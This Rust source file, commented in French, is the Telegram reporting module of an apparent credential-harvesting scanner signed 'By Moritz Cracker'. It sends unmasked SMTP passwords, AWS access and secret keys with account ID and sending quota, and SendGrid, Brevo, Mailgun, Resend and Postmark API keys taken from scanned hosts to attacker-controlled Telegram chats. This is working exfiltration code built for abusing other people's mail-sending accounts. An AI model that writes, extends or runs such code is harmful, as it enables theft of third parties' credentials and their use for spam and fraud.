//! Thread dédié Telegram avec batching et MarkdownV2
//! sync_channel(4096), flush toutes les 3s ou 10 findings

use crate::telegram::ScanResult;
use std::collections::HashMap;
use std::sync::mpsc::{sync_channel, SyncSender, Receiver, RecvTimeoutError};
use std::thread;
use std::time::Duration;

/// Utilisée seulement par `send_batch`, lui-même mort (voir plus bas) : la boucle du
/// worker (`telegram_worker_loop`) envoie chaque finding validé directement plutôt que
/// de les regrouper par host. Documenté mort dans AUDIT.md plutôt que supprimé.
#[allow(dead_code)]
const BATCH_SIZE: usize = 10;
const BATCH_TIMEOUT: Duration = Duration::from_secs(3);
const CHANNEL_SIZE: usize = 4096;

/// Message à envoyer au worker Telegram
#[derive(Debug, Clone)]
#[allow(dead_code)]
pub enum TelegramMessage {
    Finding { host: String, result: ScanResult },
    Summary { total: u64, vulnerable: u64, secrets: u64, elapsed: String },
    Shutdown,
}

/// Worker Telegram dédié qui batch les messages - Gère 2 bots (valid + invalid)
#[derive(Clone)]
pub struct TelegramWorker {
    #[allow(dead_code)]
    sender_valid: SyncSender<TelegramMessage>,
    #[allow(dead_code)]
    sender_invalid: SyncSender<TelegramMessage>,
}

impl TelegramWorker {
    pub fn spawn(
        valid_token: String,
        valid_chat_id: String,
        invalid_token: String,
        invalid_chat_id: String,
    ) -> (Self, thread::JoinHandle<()>, thread::JoinHandle<()>) {
        let (tx_valid, rx_valid) = sync_channel(CHANNEL_SIZE);
        let (tx_invalid, rx_invalid) = sync_channel(CHANNEL_SIZE);
        
        let handle_valid = thread::spawn(move || {
            telegram_worker_loop(valid_token, valid_chat_id, rx_valid);
        });

        let handle_invalid = thread::spawn(move || {
            telegram_worker_loop(invalid_token, invalid_chat_id, rx_invalid);
        });

        (
            Self {
                sender_valid: tx_valid,
                sender_invalid: tx_invalid,
            },
            handle_valid,
            handle_invalid,
        )
    }

    /// Envoie un finding au bon bot selon validation.valid
    #[allow(dead_code)]
    pub fn send_finding(&self, host: String, result: ScanResult) {
        let is_valid = result.validation.as_ref().map_or(false, |v| v.valid);
        let sender = if is_valid {
            &self.sender_valid
        } else {
            &self.sender_invalid
        };
        let _ = sender.try_send(TelegramMessage::Finding { host, result });
    }

    /// Envoie le résumé final aux 2 bots
    #[allow(dead_code)]
    pub fn send_summary(&self, total: u64, vulnerable: u64, secrets: u64, elapsed: String) {
        let msg = TelegramMessage::Summary {
            total,
            vulnerable,
            secrets,
            elapsed: elapsed.clone(),
        };
        let _ = self.sender_valid.try_send(msg.clone());
        let _ = self.sender_invalid.try_send(TelegramMessage::Summary {
            total,
            vulnerable,
            secrets,
            elapsed,
        });
    }

    /// Arrête proprement les 2 workers
    #[allow(dead_code)]
    pub fn send_shutdown(&self) {
        let _ = self.sender_valid.send(TelegramMessage::Shutdown);
        let _ = self.sender_invalid.send(TelegramMessage::Shutdown);
    }
}

/// Boucle principale du worker - Envoie TOUS les findings reçus (valid ou invalid)
fn telegram_worker_loop(token: String, chat_id: String, rx: Receiver<TelegramMessage>) {
    let bot = TelegramBot::new(token, chat_id);
    let _batches: HashMap<String, Vec<ScanResult>> = HashMap::new();

    loop {
        match rx.recv_timeout(BATCH_TIMEOUT) {
            Ok(TelegramMessage::Finding { host, result }) => {
                // Envoyer directement avec ou sans validation
                if let Some(ref validation) = result.validation {
                    bot.send_validated_finding(&host, &result, validation);
                } else {
                    // Finding sans validation (erreur/timeout)
                    bot.send_unvalidated_finding(&host, &result);
                }
            }
            Ok(TelegramMessage::Summary { total, vulnerable, secrets, elapsed }) => {
                bot.send_summary(total, vulnerable, secrets, &elapsed);
            }
            Ok(TelegramMessage::Shutdown) => {
                break;
            }
            Err(RecvTimeoutError::Timeout) => {
                // Nop
            }
            Err(RecvTimeoutError::Disconnected) => break,
        }
    }
}

#[derive(Debug)]
pub struct TelegramBot {
    token: String,
    chat_id: String,
    client: reqwest::blocking::Client,
}

impl TelegramBot {
    pub fn new(token: String, chat_id: String) -> Self {
        let client = reqwest::blocking::Client::builder()
            .timeout(Duration::from_secs(10))
            .build()
            .unwrap_or_else(|_| reqwest::blocking::Client::new());

        Self { token, chat_id, client }
    }

    fn api_url(&self, method: &str) -> String {
        format!("https://api.telegram.org/bot{}/{}", self.token, method)
    }

    /// Envoie un batch de findings pour un host. Jamais appelé : `telegram_worker_loop`
    /// traite chaque `TelegramMessage::Finding` individuellement dès réception plutôt
    /// que d'accumuler un batch (le `_batches` de `telegram_worker_loop` n'est jamais
    /// rempli). Documenté mort dans AUDIT.md plutôt que supprimé.
    #[allow(dead_code)]
    fn send_batch(&self, host: &str, findings: &[ScanResult]) {
        if findings.is_empty() {
            return;
        }

        let mut message = String::new();
        message.push_str(&format!("🔍 *{}* \\({} findings\\)\n\n", escape_mdv2(host), findings.len()));

        for (i, result) in findings.iter().enumerate().take(BATCH_SIZE) {
            let emoji = if result.status < 400 { "✅" } else { "❌" };
            message.push_str(&format!(
                "{}\\. {} `{}` \\[{}\\] \\- {} secrets\n",
                i + 1,
                emoji,
                escape_mdv2(&result.path),
                result.status,
                result.secrets.len()
            ));
        }

        let payload = serde_json::json!({
            "chat_id": self.chat_id,
            "text": message,
            "parse_mode": "MarkdownV2"
        });

        let _ = self.client
            .post(&self.api_url("sendMessage"))
            .json(&payload)
            .send();
    }

    /// Envoie un finding validé avec toutes les infos EN CLAIR (pas de masquage)
    fn send_validated_finding(&self, host: &str, result: &ScanResult, _validation: &crate::types::ValidationResult) {
        let mut message = String::new();
        
        match result.family.as_str() {
            "SMTP_CONFIG" | "SMTP" => {
                // Format réel du secret: host:port:user:password
                let parts: Vec<&str> = result.secrets.first()
                    .map(|s| s.value.split(':').collect())
                    .unwrap_or_default();
                
                let smtp_host = parts.get(0).unwrap_or(&"");
                let smtp_port = parts.get(1).unwrap_or(&"587");
                let smtp_user = parts.get(2).unwrap_or(&"");
                let smtp_pass = parts.get(3).unwrap_or(&"");
                
                // Toujours utiliser smtp_user (le vrai username)
                let final_user = if !smtp_user.is_empty() {
                    smtp_user
                } else if let Some(ref from) = result.mail_from {
                    from.as_str()
                } else {
                    "N/A"
                };
                
                let from_email = result.mail_from.as_deref().unwrap_or("N/A");
                
                message.push_str("📨 *NEW SMTP  +1*\n\n");
                message.push_str(&format!("🖥️ *Host :* {}\n", &result.url));
                message.push_str(&format!("🌐 *SMTP Host :* {}\n", if smtp_host.is_empty() { "N/A" } else { smtp_host }));
                message.push_str(&format!("🔌 *SMTP Port :* {}\n", smtp_port));
                message.push_str(&format!("👤 *SMTP User :* {}\n", if final_user.is_empty() { "N/A" } else { final_user }));
                message.push_str(&format!("🔑 *SMTP Password :* {}\n", if smtp_pass.is_empty() { "N/A" } else { smtp_pass }));
                message.push_str(&format!("📩 *From Email :* {}\n\n", if from_email == "N/A" || from_email.is_empty() { "N/A" } else { from_email }));
                message.push_str("ᴮʸ ᴹᴼᴿᴵᵀᶻ ᶜᴿᴬᶜᴷᴱᴿ");
            }
            "AWS" | "AWS_SECRET" => {
                let parts: Vec<&str> = result.secrets.first()
                    .map(|s| s.value.split(':').collect())
                    .unwrap_or_default();
                
                let access_key = parts.get(0).unwrap_or(&"N/A");
                let secret_key = parts.get(1).unwrap_or(&"N/A");
                let email = result.mail_from.as_deref().unwrap_or("N/A");
                
                // Extraire metadata de validation si présente
                let (region, account_id, status, quota_max, quota_sent) = if let Some(ref val_result) = result.validation {
                    if !val_result.metadata.is_null() {
                        let meta = &val_result.metadata;
                        let region = meta.get("region").and_then(|v| v.as_str()).unwrap_or("unknown");
                        let account_id = meta.get("account_id").and_then(|v| v.as_str()).unwrap_or("unknown");
                        let status = meta.get("status").and_then(|v| v.as_str()).unwrap_or("unknown");
                        
                        let quota = meta.get("quota");
                        let quota_max = quota.and_then(|q| q.get("max_24h")).and_then(|v| v.as_str()).unwrap_or("N/A");
                        let quota_sent = quota.and_then(|q| q.get("sent_24h")).and_then(|v| v.as_str()).unwrap_or("N/A");
                        
                        (region, account_id, status, quota_max, quota_sent)
                    } else {
                        ("unknown", "unknown", "unknown", "N/A", "N/A")
                    }
                } else {
                    ("unknown", "unknown", "unknown", "N/A", "N/A")
                };
                
                message.push_str("☁️ *NEW AWS +1*\n\n");
                message.push_str("━━━━━━━━━━━━━━━━━━\n\n");
                message.push_str(&format!("🖥 *Host :* {}\n", host));
                message.push_str(&format!("🌍 *Region :* {}\n", region));
                message.push_str(&format!("🆔 *Account ID :* {}\n\n", account_id));
                message.push_str(&format!("📩 *Email :* {}\n", email));
                message.push_str(&format!("🔑 *Access Key :* {}\n", access_key));
                message.push_str(&format!("🔐 *Secret Key :* {}\n\n", secret_key));
                message.push_str(&format!("📊 *Status :* {}\n", status));
                message.push_str(&format!("📦 *Quota (24h) :* {} / {}\n\n", quota_sent, quota_max));
                message.push_str("ᴮʸ ᴹᴼᴿᴵᵀᶻ ᶜᴿᴬᶜᴷᴱᴿ");
            }
            "SENDGRID_KEY" | "SendGrid" => {
                message.push_str(&format!("+1 new sendgrid ({})\n", result.url));
                message.push_str(&format!("host : {}\n", host));
                
                if let Some(secret) = result.secrets.first() {
                    message.push_str(&format!("API key: {}\n", secret.value));
                }
                
                if let Some(ref from) = result.mail_from {
                    message.push_str(&format!("from mail: {}\n", from));
                } else {
                    message.push_str("from mail: \n");
                }
            }
            "BREVO_KEY" | "Brevo" => {
                message.push_str(&format!("+1 new brevo ({})\n", result.url));
                message.push_str(&format!("host : {}\n", host));
                
                if let Some(secret) = result.secrets.first() {
                    message.push_str(&format!("API key: {}\n", secret.value));
                }
                
                if let Some(ref from) = result.mail_from {
                    message.push_str(&format!("from mail: {}\n", from));
                } else {
                    message.push_str("from mail: \n");
                }
            }
            "MAILGUN_KEY" | "MAILGUN_DOMAIN" | "Mailgun" => {
                message.push_str(&format!("+1 new mailgun ({})\n", result.url));
                message.push_str(&format!("host : {}\n", host));
                
                let parts: Vec<&str> = result.secrets.first()
                    .map(|s| s.value.split(':').collect())
                    .unwrap_or_default();
                
                let api_key = parts.get(0).unwrap_or(&"");
                let domain = parts.get(1).unwrap_or(&"");
                
                message.push_str(&format!("API key: {}\n", api_key));
                message.push_str(&format!("Domain: {}\n", domain));
                
                if let Some(ref from) = result.mail_from {
                    message.push_str(&format!("from mail: {}\n", from));
                } else {
                    message.push_str("from mail: \n");
                }
            }
            "RESEND_KEY" | "Resend" => {
                message.push_str(&format!("+1 new resend ({})\n", result.url));
                message.push_str(&format!("host : {}\n", host));
                
                if let Some(secret) = result.secrets.first() {
                    message.push_str(&format!("API key: {}\n", secret.value));
                }
                
                if let Some(ref from) = result.mail_from {
                    message.push_str(&format!("from mail: {}\n", from));
                } else {
                    message.push_str("from mail: \n");
                }
            }
            "POSTMARK_KEY" | "Postmark" => {
                message.push_str(&format!("+1 new postmark ({})\n", result.url));
                message.push_str(&format!("host : {}\n", host));
                
                if let Some(secret) = result.secrets.first() {
                    message.push_str(&format!("API key: {}\n", secret.value));
                }
                
                if let Some(ref from) = result.mail_from {
                    message.push_str(&format!("from mail: {}\n", from));
                } else {
                    message.push_str("from mail: \n");
                }
            }
            _other => {
                return;
            }
        }
        
        self.send_message(&message);
    }

    /// Envoie un finding sans validation EN CLAIR (pas de masquage)
    fn send_unvalidated_finding(&self, host: &str, result: &ScanResult) {
        // Même logique que send_validated_finding
        self.send_validated_finding(host, result, &crate::types::ValidationResult {
            valid: false,
            details: "Not validated".to_string(),
            metadata: serde_json::Value::Null,
        });
    }

    pub fn send_message(&self, text: &str) {
        let payload = serde_json::json!({
            "chat_id": self.chat_id,
            "text": text,
            "parse_mode": "Markdown"
        });

        let _ = self.client
            .post(&self.api_url("sendMessage"))
            .json(&payload)
            .send();
    }

    pub fn send_summary(&self, total: u64, vulnerable: u64, secrets: u64, elapsed: &str) {
        let message = format!(
            "\\=\\=\\=\\=\\= *SCAN TERMINÉ* \\=\\=\\=\\=\\=\n\n\
            📊 URLs: `{}`\n\
            🎯 Vulnérables: `{}`\n\
            🔐 Secrets: `{}`\n\
            ⏱ Durée: `{}`",
            total, vulnerable, secrets, escape_mdv2(elapsed)
        );

        let payload = serde_json::json!({
            "chat_id": self.chat_id,
            "text": message,
            "parse_mode": "MarkdownV2"
        });

        let _ = self.client
            .post(&self.api_url("sendMessage"))
            .json(&payload)
            .send();
    }

    pub fn test_connection(&self) -> anyhow::Result<bool> {
        match self.client.get(&self.api_url("getMe")).send() {
            Ok(resp) => Ok(resp.status().is_success()),
            Err(_) => Ok(false),
        }
    }


}

/// Échappe tous les caractères spéciaux MarkdownV2 (14 chars)
fn escape_mdv2(text: &str) -> String {
    const SPECIAL: &[char] = &['_', '*', '[', ']', '(', ')', '~', '`', '>', '#', '+', '-', '=', '|', '{', '}', '.', '!', '\\'];
    text.chars()
        .flat_map(|c| {
            if SPECIAL.contains(&c) {
                vec!['\\', c]
            } else {
                vec![c]
            }
        })
        .collect()
}


